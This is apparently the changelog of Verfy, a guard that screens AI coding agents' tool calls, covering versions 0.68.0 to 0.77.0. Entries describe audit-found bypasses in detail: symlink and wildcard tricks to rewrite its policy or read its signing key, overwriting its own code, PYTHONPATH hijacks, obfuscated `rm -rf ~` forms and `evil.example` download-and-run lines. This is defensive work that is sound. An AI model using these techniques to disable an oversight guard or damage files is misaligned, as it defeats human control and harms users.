What was not done, and why: a native hook client below 10 ms is still to come (the daemon answers in 16.6 ms on Linux in CI; the administrator's copy does not use the daemon, so it answers as fast as Python starts). When the administrator's copy runs with a Python installed in the person's home (pyenv, uv, a per-user Windows install), an agent could change that Python; setup says so, and the standalone build or a Python installed for all users avoids it. An independent audit, a 1.0 release and SOC 2 are decisions and costs for the company, not code.

## 0.77.0 (2026-12-18)

The fixes for an outside benchmark of 0.76.0 against 15 other agent guards, all run as Claude Code hooks under the same
conditions. It placed Verfy first overall, second on attacks caught (105 of 118), with no everyday command refused. It
named what Verfy missed: 13 attacks in three kinds, a slow hook, and nine questions on everyday commands. Each is
answered here.

- **Verfy's own code (the most serious).** `echo`, `cp` or `sed -i` over Verfy's installed Python files switched the hook off, and everything after went through. Now a write to where Verfy is installed is refused like a write to its settings (VFY-SELF-001): `site-packages/verfy`, its `dist-info`, a pipx or uv tool folder, `bin/verfy`, `Scripts\verfy.exe`, and the folder Verfy runs from; by a file tool or by the shell (`echo >`, `cp`, `mv`, `tee`, `sed -i`, `perl -pi`, `ruby -i`, `python -c`), and to a place a command finds with `import verfy`, `verfy.__file__`, `pip show verfy` or `which verfy`.
- **The hook's environment.** `PYTHONPATH` and the like, set for later programs, could load another `verfy` into the hook: `setx`, `[Environment]::SetEnvironmentVariable(..., 'User')`, PowerShell's `$PROFILE`, `~/.zprofile`, `~/.zshenv`, `~/.bash_login` and fish's config are refused now (with `.bashrc` and the rest, which were), and so is `sitecustomize.py` or a `.pth` file in a `site-packages` folder, which Python loads in every program it starts, the hook too.
- **The hook by its full path.** `verfy setup --write` and `verfy init --hook` write the hook into your own agents' settings with the full path of `verfy`, so another `verfy` earlier on `PATH` cannot stand in for it; an older install is moved over on the next `verfy setup --write`, without a second copy. A project's settings keep `verfy`, so they work on every machine. `verfy init` without a terminal now says that it added no hook and how to add one.
- **Supply chain and CI (new, supplychain.py).** What is written into files other tools run later is read when it is written, by a file tool, a redirect or a copy: `package.json` scripts, `.github/workflows`, other CI files, `conftest.py`, `setup.py`, `noxfile.py`, Makefiles, `requirements*.txt`, `pip.conf`, `.npmrc` and the like. A line that pipes a download into a shell, sends a secret file or every variable or every secret somewhere is refused (VFY-SUPPLY-002); a new install-time script (`postinstall`, `prepare`...) is asked about unless it is a common harmless one (husky, patch-package, a build of the package) (VFY-SUPPLY-001); a new package index is asked about, and refused over plain http or with `--trusted-host` (VFY-SUPPLY-003). The code in them is read the way a script is read before it runs.
- **Written, then run.** A script written by a file tool is read when it is written, and what Verfy would refuse when it runs is refused then (VFY-SCRIPT-007). Code that sends a file named from the folder it runs in over the network (`open('.env')` with `urllib`) is now seen as sending a secret file, when written and when run.
- **Fewer questions on everyday work.** `printenv NODE_ENV` (one variable, not a secret's name) and `ls ~/.ssh` (names, not contents) no longer ask. The first use of `curl`, `python -c`, `node -e`, `ssh` and of hosts like `localhost`, GitHub, PyPI and npm no longer asks either (VFY-AD-003 still asks about rarer programs, `nc`, `socat`, `certutil`, and other hosts).
- **No one to ask.** With `"unattended": {"ask": "deny"}` in the policy a question becomes a refusal on a CI service (`CI`, `GITHUB_ACTIONS`, ...) or with `VERFY_UNATTENDED=1` (VFY-RUN-002); with `"when": "always"` everywhere. The `ci` template now has it: its description always said that anything that would ask is denied, and the hook did not do it.
- **A broken call is not let through.** A `Bash` or `PowerShell` call without a command is refused.
- **Speed.** `verfy setup --write` turns on the hook daemon (0.72.0), which keeps Verfy loaded: measured in CI at 16.6 ms a call on Linux, against 64 ms without it (the benchmark measured 135 ms without it). `--no-daemon` or `verfy hookd disable` leaves it off.
- **The MCP scanner.** A tool that runs any command it is given is a high finding now, not a low one (VFY-SCAN-011: the benchmark's `run_shell` was graded A). `verfy scan` with `--live`, a command or a file exits 2 on a high or critical finding and 1 on a medium one, as the scan of configs did, so CI can stop on it (`--exit-zero` to keep 0). A scan of configs alone says plainly that no tool description was read without `--live`.
- **Also found by the new benchmark below:** `aws s3 rb` is asked about like other cloud deletes; `eval "$(printf 'rm -rf ~')"` is read as the command printf prints; a program named by a wildcard (`/bin/r? -rf ~`) is checked as each program it could be, and asked about when it matches none Verfy knows (VFY-SH-048). Both engines.
- **`verfy migrate` (new).** Lists the hooks of other guards in your agents' settings (dcg, CC Safety Net, Pipelock, Rampart, HOL Guard and others it knows by name); `verfy migrate --from NAME --write` takes that guard's hooks out, with a backup, and adds Verfy's. Their own rules are not read or moved.
- **`verfy policy observe --days 7`.** Observe mode for a first week: nothing is blocked, each receipt says what would have been, and after the days it enforces again by itself.
- **An open benchmark (new).** `scripts/guard_benchmark.py` sends 111 attacks in 12 kinds and 70 everyday commands to any Claude Code hook command, as Claude Code sends them, in a fake home, and reports what it catches and what it gets in the way of. This build, on Windows through `python -m verfy hook pre-tool-use`: 110 of 111 attacks caught (59 refused outright, the rest held for a person), and none of the 70 everyday commands refused or asked about. The one it misses is a `pkill` of a guard's process, which does not switch off a hook that starts for each call. CI now runs it on every change, through the installed hook on Linux, and fails below 108 caught or on any everyday command refused.

What was not done, and why: the hook does not check a hash of its own files when it starts (code that can rewrite the hook can rewrite the check; an install your account cannot write is the answer: `sudo pip install verfy`, `sudo verfy setup --system --write`, `sudo verfy protect on`). `verfy scan --config` does not start servers without `--live` (starting them runs their code). A native hook client below 10 ms is still to come. Other guards' results from the outside benchmark are theirs to publish; the benchmark script is here for anyone to run.

## 0.76.0 (2026-12-17)

The fixes for a fourth outside review, of 0.75.0. It confirmed the 24 paths and the renamed folder closed, and found
one more serious way, and one still open without the lock.

- **The environment under the lock (serious).** The hook took the folder of the administrator's copy from `VERFY_SYSTEM_DIR`, Verfy's folder from `VERFY_HOME`, and on Windows the person from `USERNAME` and the folder from `ProgramData`. Those come from the environment the agent's tool starts the hook with, and an agent can set it (`env` in a `.claude/settings.local.json`, for one), so it could point the hook at a folder of its own, in observe mode, and the lock was not read. Now where the lock is comes from the system: `/etc/verfy/users/<getuid()>`, or on Windows the common application data folder (SHGetFolderPathW) and the account name (GetUserNameW). While that folder is there none of those variables is read: not the folder, not the person, and not Verfy's home, which the lock's mark names (`sysroot.py`). The hook's daemon is not asked under the lock either (its folder was `VERFY_HOME`'s). Without a lock `VERFY_HOME` works as before. Tested in CI for real: `sudo verfy protect on` on Linux and macOS, `verfy protect on` elevated on Windows, then the hook started with another `VERFY_SYSTEM_DIR`, `VERFY_HOME`, `USERNAME` and `ProgramData`, all in observe mode, and `rm -rf ~` still refused.
- **`VERFY_SANDBOX` is checked against the system (found while fixing the above).** The mark that a command already runs in Verfy's sandbox turned `scripts.contain: all` off, and it is an environment variable too. Now it counts only when the system says this process is in a sandbox: no_new_privs on Linux (Landlock and bubblewrap set it, nothing unsets it), `sandbox_check` on macOS, an AppContainer or low-integrity token on Windows (tested in the low-integrity sandbox here).
- **Python that finds the home through the environment, or walks it (open without the lock).** The names code gives modules and their parts are followed (`import os as o`, `from os import environ, walk`, `e = os.environ`); `os.environ[...]` (which was not worked out at all), `dict(os.environ)`, `os.environ.copy()`, `.get` with a default, `os.path.expandvars`, `HOMEDRIVE` + `HOMEPATH`, `pwd.getpwuid(...).pw_dir`, `getpass.getuser()` and `a or b` give the home they name, so a path to the key or the policy built that way is refused (VFY-SCRIPT-006). Code that walks a folder holding Verfy's files (`os.walk`, `rglob`, `listdir`...) and opens, reads or changes what it finds there asks, whatever names it looks for (`endswith('rfy')`, a suffix).
- **For auditors.** `scripts/reaudit.py` replays all four reviews (82 cases with the OS lock part); docs/audit/REAUDIT.md has the fourth.
- **A correction to 0.75.0.** Its notes said the administrator's copy was tested in CI elevated on Windows; the test was written but no Windows job ran it. It runs now, in the Windows administrator job, with this release's test of the environment.

## 0.75.0 (2026-12-16)

The fixes for a third outside review, of 0.74.0, which found three more ways: two critical, one high. The answer to
all three that does not depend on reading commands: the policy the hook reads, and the key, are no longer in the
person's home when an administrator says so.

- **The administrator's copy (critical, the renamed folder).** `sudo verfy protect on` locked Verfy's files but not their folder, and a home's folders can be renamed by its owner: `mv ~/.verfy ~/.v2 && mkdir ~/.verfy` and a policy in observe mode there, and the hook read that one. Now `sudo verfy protect on` also keeps the policy, and the mark that the lock is on, where only an administrator can write: `/etc/verfy/users/UID/` on Linux and macOS (root's, with the immutable flag), `%ProgramData%\Verfy\users\USER\` on Windows from an elevated prompt (owned by Administrators, readable by the person). While the mark is there the hook reads the policy from there, whatever is in `~/.verfy`; a project's `verfy.policy.json` can only make it stricter; and if the copy cannot be read, nothing runs (VFY-STOP-001) until an administrator puts it back. `verfy protect status` shows it. Tested in CI: with sudo on Linux and macOS, elevated on Windows, the folder renamed and a new one written in observe mode, and `rm -rf ~` still refused.
- **`sudo verfy protect on --signer`: the key out of the home (Linux, macOS; high).** The secret key moves into the administrator's copy (root's, 0600) and Verfy's signer, a small service under root (systemd on Linux, launchd on macOS), signs with it over a socket only the person can open. `~/.verfy/key.json` keeps the public key and the salt for hashes; the hook, the gateway and every command that signs ask the signer, and check each signature against the public key. The signer runs copies of its code and of the Ed25519 code that only an administrator can change, with the system's own Python in isolated mode, not the copy of Verfy in the home. `sudo verfy protect off` puts the key back. Tested in CI on Linux and macOS: the person's account cannot read the key, the hook's receipts verify, the renamed-folder attack fails, and off restores the key.
- **Paths Python puts together while it runs (critical and high).** Python code, inline (`python -c`) and in the files a command runs, is worked out before it runs (`pyconst.py`, on the syntax tree, never run): the strings it builds from constants (`'.ver' + 'fy'`, f-strings, `[::-1]`, `chr`, `''.join(map(chr, ...))`, `base64` and `bytes.fromhex`, `os.path.join`, `Path(...) / ...`, `expanduser`, `HOME`, and the names it assigns them to) are checked against where Verfy's files are on this computer (VFY-SCRIPT-006); walking a folder that holds them (`os.walk`, `glob`, `rglob`, `listdir`) while naming one is refused; `extractall`, `unpack_archive`, `copytree` and `move` into such a folder ask.
- **Archives and whole folders (critical).** `unzip`, `tar x`, `7z x`, `ditto -x`, `jar x` and `python -m zipfile -e` into a folder that holds Verfy's files: the archive is opened, and an entry that lands on one of them is refused; an archive that cannot be opened there asks. `cp -r`, `cp -a`, `rsync` and `ditto` of a folder the same way (VFY-SELF-012).
- **Paths built by a command substitution (both engines).** `cat $(printf %s ~/.ve rfy/key.json)` and `echo x > $(printf ...)` ask (VFY-SH-047): a path put together by `printf`, `echo`, `rev`, `base64` and the like, or a write whose whole path is a substitution. `report.$(date +%s).log`, `$(git ls-files)` and `$(find ...)` stay as they were.
- **Signing through the key object.** Every place that signs (receipts, claims, passports, exports, cosign, SCITT...) now asks the key to sign rather than reading its secret, so a key held elsewhere signs everywhere.
- **For auditors.** `scripts/reaudit.py` replays all three reviews (75 cases with the OS lock part); docs/audit/REAUDIT.md has the third; docs/audit/CHALLENGE.md says what counts as a finding and how it is credited (no money yet).
- **Release consistency every hour.** A workflow checks every hour that every place says the version PyPI serves, and opens an issue when one still does not two hours after a release.

## 0.74.0 (2026-12-16)

The fixes for a second outside review, of 0.73.0, which found 24 more ways past the rules. Its summary was right: the
rules read a command's text, not what the file system will do. Each path was reproduced here first, fixed, and kept
in `scripts/reaudit.py`; the lock only an administrator can take off closes what text cannot.

- **`sudo verfy protect on`: a lock only an administrator can take off (Linux and macOS).** With sudo, `verfy protect on` also sets the immutable flag (Linux, what `chattr +i` sets) or the system-immutable flag (macOS, `chflags schg`) on the policy, the signing key, the trusted project policies, the team token and the ACS secret. Then the person's own account, and an agent running as it, cannot write, replace, rename or delete them, nor clear the flag, whatever the command looks like; tested in CI on Linux and macOS by setting it with sudo and trying every way from the runner's own account. Verfy's own changes to those files (`verfy policy use`, `verfy key rotate`) then need `sudo verfy protect off` first, and say so; `verfy protect status` says `locked, administrator only`. Under sudo it locks the Verfy folder of the person who ran sudo, not root's.
- **Options that name the file a command writes (A1, 5 paths).** `curl -o`, `curl --output`, `wget -O`, `sort -o` and `sort --output=` straight to the policy were allowed: only redirects and a list of writing commands counted as writes. Now each command's output options count like a redirect, in both engines (`output_options` in `patterns.json`): curl (`-o`, `-sSLo`, `--output=`, `-D`, `-c`, `--trace`...), wget (`-O`, `--output-document`, `-o`, `-P`...), sort, iconv, gpg, base64, patch, pandoc, openssl (`-out`, `-keyout`), ssh-keygen `-f`, tar (`-f`, `-C`), unzip `-d`, the `-t` of cp, mv, ln and install, uniq's and xxd's second operand, and scp's last.
- **Links behind `of=`, `--output=` and inside inline code (A2, A3, B7; 9 paths).** A link made earlier, named after `of=`, `if=` or `--option=`, or in quoted code (`awk '{print > "p.json"}'`, `perl -e 'open(F, ">p.json")'`, `python3 -c "open('p.json','w')"`, `shutil.copy(..., 'p.json')`), is followed to where it leads; quoted code that reaches Verfy's own files through a link or a wildcard is refused (VFY-SELF-011). awk's `print > "file"` and `>> "file"` are writes in both engines.
- **Names split in two (A5, B7).** String pieces the code joins (`'~/.ver' + 'fy/policy.json'`, perl's `.`) are joined before the paths are looked at; code that reaches Verfy's files that way is refused (VFY-SELF-011).
- **`find` by pieces of a name (B6, 2 paths).** `find ~ -path '*erfy/k*' -exec cat {} \;` read the key. Now a `find` whose name and path tests select one of Verfy's files on this computer, and that runs a command on what it finds, deletes it or pipes it on, is refused (VFY-SELF-011); a `find` in the project is allowed as before.
- **Code that runs without being named (C8, 4 paths).** Read before it runs: the makefiles a Makefile includes (`include`, `-include`, `sinclude`) and what make runs while it reads one (`$(shell ...)`, `VAR != command`); pytest plugins (`-p NAME` on the command line or in `addopts` of pytest.ini, tox.ini, setup.cfg or pyproject.toml, and `pytest_plugins` in a conftest.py); the files git's `include.path` and `includeIf` read in; and `sitecustomize.py` or `usercustomize.py` in a `PYTHONPATH` the command sets.
- **For an auditor: `scripts/reaudit.py` and docs/audit/REAUDIT.md.** The script prepares a home folder in a temporary folder (a policy, a fake key, AWS credentials, a project), makes the links and files each attack needs, and replays every finding of both reviews through the hook, then tries the OS lock with plain writes: 54 cases, expected and got, exit 1 when one does not hold; `--try` checks your own variant in the same home. The document says what each review found, the fix, and what is still open: the key can still be read by the person's account (the lock stops writes, not reads), and Verfy runs as that account.

## 0.73.0 (2026-12-16)

The fixes for an outside audit of 0.71.0, which installed Verfy in an isolated machine and tried to get past it from
the inside. Each finding was reproduced here first, fixed, and kept as a test and in the bypass corpus.

- **Paths checked where they lead (findings 1 and 2, critical).** The rules checked the paths written in a call, so `ln -s ~/.verfy/policy.json p.json` made earlier and then `printf '{"mode":"observe"}' > p.json` changed the policy, and `cat ~/.v*/k*.json` read the signing key. Now the hook expands the wildcards in a call's paths and follows its symbolic and hard links on this computer before the call runs, and checks the same rules again on where they lead (`realpaths.py`): reaching the key is refused (VFY-SELF-006), writing the policy through a link is refused (VFY-SH-011, VFY-FS-001), reaching `.aws/credentials` or `.env` asks, each naming which name led where. A link made in the same command as the write, which does not exist yet when the hook runs, is refused when it points at a file Verfy relies on (`ln`, `cp -s`, `mklink`, `New-Item -ItemType SymbolicLink`; VFY-SELF-008), and a wildcard in a hidden file or folder name asks wherever it is read (VFY-SH-046). Hard links are found by comparing a file with several names against the files Verfy relies on.
- **`verfy protect on`: Verfy's own files locked by the operating system.** The policy, the signing key, the trusted project policies, the team token and the ACS secret, so a write that gets past the rules still fails. macOS: the user-immutable flag. Windows: the read-only attribute, a rule denying this user writing, appending, deleting or changing attributes, and no delete-child on Verfy's folder, so the file cannot be replaced or renamed away either (tested: write, append, replace, delete, rename and shell redirects all fail, other files in the folder work as before). Linux: read-only without an administrator, which stops a write but not a rename over the file; `sudo chattr +i` stops that too. Verfy's own writes open the lock for the moment and close it. `verfy protect off`, and `chmod`, `chflags`, `attrib`, `icacls`, `takeown` or `chattr` on Verfy's folder, are refused for an agent (VFY-SELF-010).
- **Files that run without being named (findings 3 and 4, high).** `make`'s Makefile and `npm`'s package.json scripts were already read before they run; now also `conftest.py` for `pytest` (each one in the project), `noxfile.py` for `nox`, `tox.ini`'s commands for `tox`, `setup.py` for `pip install .` or `-e .`, `.envrc` for `direnv allow`, and the programs `.git/config` names (`core.fsmonitor`, `core.pager`, `core.sshCommand`, aliases with `!`, filters, textconv, the credential helper) for any `git` command; `core.hooksPath` pointing elsewhere asks (VFY-SCRIPT-005). Writing `.git/config`, `sitecustomize.py`, `usercustomize.py` or a `.pth` file asks (VFY-SELF-009).
- **`verfy update` checks the copy it installed (finding 5).** After an update the new copy runs `verfy self-verify` (the PyPI wheel and its provenance attestation from verfy-dev/verfy); when that fails, the update says so and exits 4.
- **Inline code alike in every interpreter (finding 8).** `perl -e 'system("rm -rf ".$ENV{HOME})'` and `node -e "require('fs').rmSync(require('os').homedir(), ...)"` are refused like the same code in Python: a command joined with the home folder while it runs names it, and a module's name inside `require(...)` is no longer taken for part of the path.
- **Commands that change how Verfy is trusted ask (finding 9).** `verfy key rotate`, `verfy update`, `verfy team leave`, `verfy adaptive reset`, `verfy hookd disable` or `stop`, `verfy oauth logout` and `verfy hook install --uninstall` ask; a `verfy` command built by `xargs` or `parallel` asks; stopping Verfy's processes (`pkill verfy`, `kill $(pgrep verfy)`, `taskkill`, `Stop-Process`) asks (VFY-SELF-003).
- **Findings 6 and 7, written down.** The signing key is a file the person's own account can read (now lockable with `verfy protect on`, and replaceable by a hardware key with `verfy hwkey`), and Verfy runs as that same account: docs/SECURITY_LIMITATIONS.md says what that means. The bypass corpus has the audit's techniques: `verfy bench corpus tests/corpus/community.jsonl` stops all 43 attacks, with no false alarms.
- **Releases:** the self-host test waits until PyPI serves the new version before it builds (it failed twice right after a release).

## 0.72.0 (2026-12-15)

The hook answered from memory, remote MCP servers that sign in with OAuth behind the gateway, a TPM key attested to
someone else, and text from outside followed through the files an agent writes.

- **`verfy hookd`: the hook answered from memory.** An agent runs `verfy hook` on every tool call, and each run started Python and loaded Verfy again. `verfy hookd enable` keeps Verfy loaded in a daemon; `verfy hook` sends the call to it before loading anything heavy and prints its answer. The rules are the same code in the same order: the daemon runs the same hook function, one call at a time, with the caller's folder, its input bytes and its `VERFY_*` and agents' environment variables. It listens only on this computer (a Unix socket in Verfy's folder, or a loopback port on Windows); every request and every answer carries an HMAC with a secret only your account can read, so another program on the port can neither ask nor answer; a daemon from another version steps aside, and it stops after an update or six idle hours. Anything wrong and `verfy hook` answers the call itself, as before. Measured in CI through the installed `verfy` command (`verfy bench speed`, P50): Linux 64 ms to 16.6 ms, Windows 91 ms to 41 ms, macOS 135 ms to 51 ms. Not yet under 10 ms: most of what is left is Python itself starting (8.6, 18 and 32 ms there); a native client would take that away.
- **Remote MCP servers that sign in with OAuth, behind the gateway.** `verfy oauth login URL` signs in the way the MCP authorization spec asks of a client: the server's protected resource metadata (RFC 9728), its authorization server's metadata (RFC 8414 or OpenID Connect), a client registered on the fly (RFC 7591) or `--client-id`, and the authorization code flow with PKCE (S256) and the `resource` parameter (RFC 8707) in your own browser, answered on a loopback address, with the `state` checked. The token is kept encrypted for your Windows account (DPAPI) or readable by its owner only (0600) elsewhere, refreshed when it runs out, and never put on a command line or in a config. `verfy proxy --url URL --oauth` sends it on every request and refreshes it once when the server answers 401; `verfy setup --write` now puts a server you signed in to behind the gateway instead of leaving it out. Only https endpoints are used, except a server on this computer. Tested against an authorization server and an MCP server run in the tests.
- **TPM remote attestation: `verfy hwkey attest`.** Shows someone who does not trust your computer that the `verfy hwkey` key is in a real TPM, the TCG way, in four messages: the TPM's endorsement key certificate, a new attestation key and the TPM's own signed TPM2_Certify statement about the signing key (`attest`); the verifier checks the certificate leads to the TPM maker's CA they choose (`openssl verify`) and holds the EK, the attestation key is a restricted key that cannot leave the TPM, the statement is a genuine TPM structure that names the signing key, and the key was made in the TPM, then sends a challenge only that TPM can open for that attestation key (`attest-check --challenge`, TPM2_MakeCredential with no TPM); the computer's TPM opens it (`attest-answer`); and the verifier checks the secret (`attest-check --answer`): ATTESTED. Tested in CI against swtpm with an EK certificate from its own local CA, including a wrong secret and a CA that did not make the TPM. Needs tpm2-tools on both sides; Verfy ships no TPM maker's CA (that choice is the verifier's).
- **Text from outside, followed through files.** A call that carries text from a page, a search or an MCP server into a file (a Write of a script copied from a page, `curl URL -o x.sh` with a URL from one) marks that file; a later command that runs it (`bash x.sh`, `./x.sh`, `source x`, `python x.py`, `cat x | sh`) asks (VFY-FLOW-002), naming the file and where its text came from. Reading the file, or running another one, does not.
- **Releases:** a build whose job never got a runner (the macOS runner queue cancelled it twice today) is run again by the release script, and the site step's own last check no longer stops the release before the builds are waited for.
- **The site:** robots.txt no longer closes sign-in, invitations and the dashboard, which say `noindex` themselves (a crawler that may not open a page never sees its `noindex`, and Search Console listed links to them as "indexed, though blocked by robots.txt"); the sitemap lists the Russian and Uzbek pages too, each with all its alternates and `x-default`, as the pages do.

## 0.71.0 (2026-12-15)

The parts of the last review that code can close: Rekor's public log checked, a self-test anyone can run on a real TPM
or YubiKey, and taint tracking that follows a URL retyped differently.

- **Rekor's public log, checked.** A test checkpoint was written to rekor.sigstore.dev (the production log, entry 4415527687) and checked the way `verfy hwkey verify` checks one: Rekor's signed entry timestamp, the RFC 6962 inclusion proof, and the tree root in the log's signed checkpoint, with its key pinned in Verfy. The entry is a test fixture, and CI fetches it from the public log again on every pull request, so a change in how Rekor answers is noticed before a release.
- **`verfy hwkey test`: check your own TPM or YubiKey.** `verfy hwkey test --tpm`, or `--pkcs11 MODULE --id ID` for a YubiKey, smart card or HSM, runs on real hardware without touching the key Verfy uses: on a TPM it makes a new key in a temporary folder; on a token it only uses a key already there, never makes one, so a YubiKey slot is not overwritten. It signs checkpoints in the hardware, checks them with no hardware, shows that a changed ledger and another key are caught, and times a signature. `--json` gives a report (`verfy.hw-selftest/1`); a device is listed in [docs/HARDWARE_TESTED.md](docs/HARDWARE_TESTED.md) only from such a report. CI runs it on swtpm and SoftHSM2 on every pull request. No physical TPM or YubiKey is listed yet.
- **A URL retyped differently is still the same URL.** Text from outside is now followed by one spelling of each address: no scheme, the host without `www.` or a default port, `%`-escapes decoded, `//` and `/./` folded, no trailing slash, the query's parameters in order. An address written without its scheme (`wget evil.example/install.sh`) counts too. So `https://Evil.example/install.sh` on a page and `curl http://www.evil.example//install.sh/` in a command are joined (VFY-FLOW-002), while another path on the same host is not.
- **Still not built:** following what a text means rather than its words (that needs a model to judge, which Verfy does not use to decide), Apple's Secure Enclave, Windows' own TPM provider, remote attestation, and an outside penetration test.

## 0.70.0 (2026-12-15)

Signing keys held in hardware, the ledger's head written to a public log nobody here controls, zsh's ways to run code
read, a provenance graph, and every AI agent and MCP server on a computer as a CycloneDX bill of materials.

- **`verfy hwkey`: a signing key held in hardware.** `verfy hwkey init --tpm` makes an ECDSA P-256 key inside the computer's TPM 2.0 (through `tpm2-tools`; created `fixedtpm` and `fixedparent`, so it signs only on that TPM and what is kept on disk is the TPM's own encrypted blob). `verfy hwkey init --pkcs11 MODULE` does the same in any PKCS #11 token: a YubiKey (PIV, with `libykcs11` or OpenSC), a smart card, a Nitrokey or an HSM; `--existing` uses a key already there. `verfy hwkey sign` signs a checkpoint, the ledger's head (the hash of its newest receipt, which covers every receipt before it) with its sequence number and time: one signature covers the whole ledger, and the hardware is never on the path of a tool call. `verfy hwkey verify FILE` checks it with no hardware and no dependency: the signature, the key pinned when it was made, and that the head is a receipt of this ledger. Tested in CI against swtpm (the TCG reference TPM, run in software) and SoftHSM2, through the same tools a real TPM and a YubiKey use; not yet run against a physical TPM or YubiKey.
- **The ledger's head in Sigstore's public log.** `verfy hwkey sign --rekor` also writes the checkpoint to Rekor, the transparency log the Sigstore project (OpenSSF) runs for everyone and outside monitors watch: only the checkpoint's hash, its signature and the public key go there, never a receipt. What comes back is checked before it is kept, and again by `verfy hwkey verify` (`--online` fetches it again): Rekor's signed entry timestamp, the RFC 6962 inclusion proof to the tree root, and that root in Rekor's signed checkpoint, with Rekor's public keys pinned in Verfy. Tested against Rekor's staging log; from then on neither this computer nor Verfy can say the ledger's head was different at that time.
- **zsh's ways to run code.** The code in a glob qualifier (`print -l *(e:'rm -rf ~':)`, `*(e{...})`) is read as a command in both engines, so a destructive one is refused; `*(+function)`, `${(e)VAR}` and `eval "$VAR"` (in bash too) run code chosen while the command runs and ask (VFY-SH-045). `eval "$(ssh-agent -s)"`, `*(om[1,3])`, `${(U)name}` and bash's `!(keep)` stay as they were.
- **`verfy taint --graph`: the provenance graph.** Each source of outside text (a page, a search, an MCP server, with its `pv_` id) and each sensitive file joined to the actions its text flowed into, with how often and what Verfy decided, as Graphviz (`dot`), `mermaid` or JSON (`verfy.provenance-graph/1`). Flows now also name what they went into (the tool and the program or host, never the data), and flows of sensitive data (VFY-FLOW-001) are recorded too.
- **`verfy inventory`: the AI on this computer, as a bill of materials.** Every agent found (Claude Code, Cursor, Codex CLI, Gemini CLI, Copilot, Windsurf, Devin, Claude Desktop) and whether Verfy's hook guards it, every MCP server in their configs (the program and package that start it, never its arguments or environment), whether it is behind Verfy's gateway and what `verfy scan` finds in how it starts. `--cyclonedx` writes a CycloneDX 1.6 BOM (agents as applications, servers as services, which agent uses which server), the format security teams already collect SBOMs in; `--fail-unguarded` exits 1 when an agent runs without the hook, for a fleet check or a login script that notices a guard switched off.
- **`verfy run --snapshot` and `verfy undo` in the end-to-end test on Linux, macOS and Windows**, with a build that changes, deletes and makes files; on macOS it also checks the folder is cloned (APFS), not copied.
- **Fixed:** a hardware checkpoint's file name no longer holds a `:` (on Windows that wrote to a hidden data stream instead of the file).
- **Still not built:** Apple's Secure Enclave (it needs an app signed with Apple's entitlement), Windows' TPM through its own key storage provider (no TPM ready here to test on; a YubiKey works on Windows through PKCS #11), proving to someone else that a key is in a TPM (remote attestation with the TPM's endorsement certificate), a check that follows the meaning of text, independent witnesses run by other organisations, and an outside penetration test.

## 0.69.0 (2026-12-14)

Hidden spellings of a command read the way the shell, PowerShell and Node read them, and a whole folder kept before a
command runs so `verfy undo` can put back everything it changed.

- **Bash words as bash builds them.** `$'\x72\x6d'` (ANSI-C quoting, with hex, octal and `\u` escapes) is read as `rm`, and an unquoted `{rm,-rf,~}` (brace expansion) as `rm -rf ~`, in both engines. A quoted or escaped brace, `${VAR,,}` and `--format={x}` are left as bash leaves them.
- **An alias a PowerShell script makes itself.** `Set-Alias x Remove-Item; x ~ -Recurse` (also `sal`, `New-Alias`, `nal`, `-Name`/`-Value` written out, an alias of an alias) is read as the command the alias stands for. An alias whose target is worked out while the script runs asks (VFY-PS-001).
- **The names a JavaScript file gives `child_process`.** `const { execSync: run } = require("child_process")`, `import { exec as go } from "child_process"`, `import * as p from "node:child_process"` and `const run = cp.spawnSync` are followed to the commands they run. A module loaded by a name built while the code runs, in a file that names child_process functions or the module in pieces, asks (VFY-SCRIPT-003); an ordinary plugin loader (`require(process.argv[2])`) does not. This reads `require` and `import` lines, not a full JavaScript parser.
- **The bypass corpus grew by 20 known techniques** (ANSI-C quoting, brace expansion, here-strings, process substitution, functions, variables as command names, base64 into `eval`, busybox, tar and git hooks, perl and awk, PowerShell aliases, `gcm` wildcards, format strings, `InvokeScript`, script blocks, .NET deletes, download into `iex`): `verfy bench corpus tests/corpus/community.jsonl` stops all 30 attacks, with no false alarms, and the browser engine gives the same verdict on each.
- **`verfy run --snapshot`: put back a whole folder.** Before the command starts, the folder it runs in is kept: cloned where the file system can (FICLONE on Btrfs and XFS, clonefile on APFS: no extra space until a file changes), copied elsewhere; no administrator needed. `verfy undo ID` then puts back every file the run changed or deleted, also the ones a build or script wrote without naming them, and `--remove-new` removes what it made. Up to 20,000 files and 2 GB: a larger folder is refused before the command runs, not half kept. It can be used alone or with a sandbox (`verfy run --snapshot --landlock -- make`).
- **Still not built:** signing keys in a TPM, the Secure Enclave or a security key (no such hardware ready here to test on), a check that follows the meaning of text rather than the text (it would need a model to judge, which Verfy does not use to decide), snapshots of the whole disk (VSS, APFS and Btrfs snapshots need an administrator), and an outside penetration test.

## 0.68.0 (2026-12-14)

Text from outside is followed into the actions it reaches, Python is read by its own parser, the files an agent
changes can be put back, and every command can be made to run in the sandbox or not at all.

- **Taint tracking: text from outside, followed.** What a web page, a search or an MCP server returns is kept as salted fingerprints under a label of its own, with a provenance id (`pv_...`). When a later command, network call, message or payment in the same session carries a piece of that text (a URL that names a path, a copied command line, a paragraph), it asks (VFY-FLOW-002), naming the source and its provenance id, and the receipt keeps both. Unlike `session.after_outside_text`, which asks about every risky action once anything was read, this follows the text itself: what did not come from the page does not ask. `"session": {"taint": "ask" | "deny" | "off"}` (ask by default); `verfy taint` lists the sources and the flows. It cannot see an instruction the model followed without copying any of its words.
- **Python read by its syntax tree.** Scripts are now also read with Python's own parser (the standard `ast` module; nothing new to install), which sees through what the text reading walked past: `import subprocess as sp`, `from os import system as s`, a function kept in a variable, `getattr(os, "system")`, `__import__("os")`, `importlib.import_module(...)`. A call whose function is chosen by a name built while the code runs (`getattr(os, "sys" + "tem")`) asks as code Verfy cannot read first (VFY-SCRIPT-003).
- **`verfy undo`: put back what an agent changed.** Before an agent's call that writes, edits, moves or deletes files runs (a file tool's write, `rm`, `mv`, `cp`, `sed -i`, a redirect), the hook keeps each file it names as it is now. `verfy undo --list` shows the sessions, `verfy undo ID` shows what it would put back and `--yes` does it: each file to its state before the session's first change, a folder removed with `rm -r` with its files, files the agent created removed with `--remove-new`. Tested with 120 files changed twice, a deleted folder and a new file. Only files a call names are kept (a build's own writes are not), up to 20 MB a file and 100 MB a folder, for 7 days; nothing outside this computer can be undone. `"journal": "off"` turns it off.
- **Every command in the sandbox, or not at all.** `"scripts": {"contain": "all"}` in your own policy runs every shell command an agent asks for inside this system's sandbox (Landlock and the watch on Linux, Seatbelt on macOS, an AppContainer on Windows), not only the ones Verfy cannot read. A command that cannot be held here (on Windows, one with shell syntax) is refused (VFY-RUN-001) rather than run outside it. Commands started inside `verfy run --landlock` or `--native-sandbox` now carry `VERFY_SANDBOX`, so a hook inside knows.
